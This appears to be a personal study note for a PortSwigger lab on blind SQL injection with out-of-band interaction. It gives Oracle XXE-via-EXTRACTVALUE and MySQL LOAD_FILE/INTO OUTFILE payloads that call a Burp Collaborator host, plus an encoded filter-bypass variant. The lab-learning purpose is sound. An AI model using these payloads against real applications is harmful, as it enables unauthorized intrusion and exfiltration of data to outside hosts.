---
title: "Blind SQL Injection with Out-of-Band Interaction | PortSwigger"
description: >-
  Blind SQL Injection with Out-of-Band Interaction notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Blind SQL Injection with Out-of-Band Interaction

### Blind SQL Injection with Out-of-band Interaction

{% embed URL="https://portswigger.net/web-security/SQL-injection/blind/lab-out-of-band" %}

**Short context:** the value of the `TrackingId` cookie (or other parameter) is injected into an asynchronous SQL query. The HTTP response does not reveal anything, but it is possible to cause external interaction (DNS/HTTP) to a Burp Collaborator/OAST service, which allows to exfilter or confirm execution of a payload.

<figure><img src="../../.gitbook/assets/{3D22500E-DCC2-48EB-B6B0-08E588C47033}.png" alt=""><figcaption></figcaption></figure>

### Techniques and Vectors

#### Oracle — XML External Entity (XXE) via `EXTRACTVALUE` / `xmltype`

* Principle: build an XML document containing an external entity pointing to your Collaborator subdomain. The call to `EXTRACTVALUE(xmltype(...), '/l')` evaluates the DTD and causes the outgoing HTTP/DNS request to the controlled domain:

```sql
' UNION SELECT EXTRACTVALUE(
    xmltype('<?xml version="1.0"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://BURP-COLLAB-SUBDOMAIN/"> %remote;]>'),
    '/l') FROM dual-- -
```

* Remarks: Some characters must be encoded/escaped according to context (quotes, `%` in DTD, etc.). In some cases, URL-encode parts of the payload.

#### MySQL — Network Files via `LOAD_FILE` / `SELECT... INTO OUTFILE`

* `LOAD_FILE('//BURP-COLLAB-SUBDOMAIN/a')` can cause an outgoing SMB/DNS query on environments that allow network access to the file server or resolve UNC paths.
* `SELECT... INTO OUTFILE '//BURP-COLLAB-SUBDOMAIN/a'` writes a file on a network sharing, often causing observable network interaction on the Collaborator side.
* Note: these techniques are highly dependent on configuration (DB account privileges, server options, outgoing network access).

#### Practical Notes

* For Burp Collaborator / OAST, use the subdomain provided (e.g. `abcd.oastify.com`) in the URL/path of the entity or UNC path.
* Some servers truncate/filter the payloads: test different variations in encoding (URL-encode, `%` escape → `%25`, comment variations, etc.).
* When the Collaborator request arrives, you have proof of OOB execution (DNS/HTTP/SMB), which confirms the vulnerability.

#### Example — Variant with Encoding (note: You Have Already Tested and Received the Request)

* Encoded example (you have presented):

    ```sql
    ' union SELECT EXTRACTVALUE(xmltype('<?xml version="1.0"?><!DOCTYPE root [ <!ENTITY %25 remote SYSTEM "http://vwvitjrnb8um4dlf2x9blfuy3p9gxbl0.oastify.com"> %25remote%3b]>'),'/l') FROM dual-- -
    ```

→ `%` encoding → `%25` and `;` → `%3b` to bypass certain filters/parsings.

<figure><img src="../../.gitbook/assets/{37815FA9-3A15-4291-96D9-8DD2B861396A}.png" alt=""><figcaption></figcaption></figure>
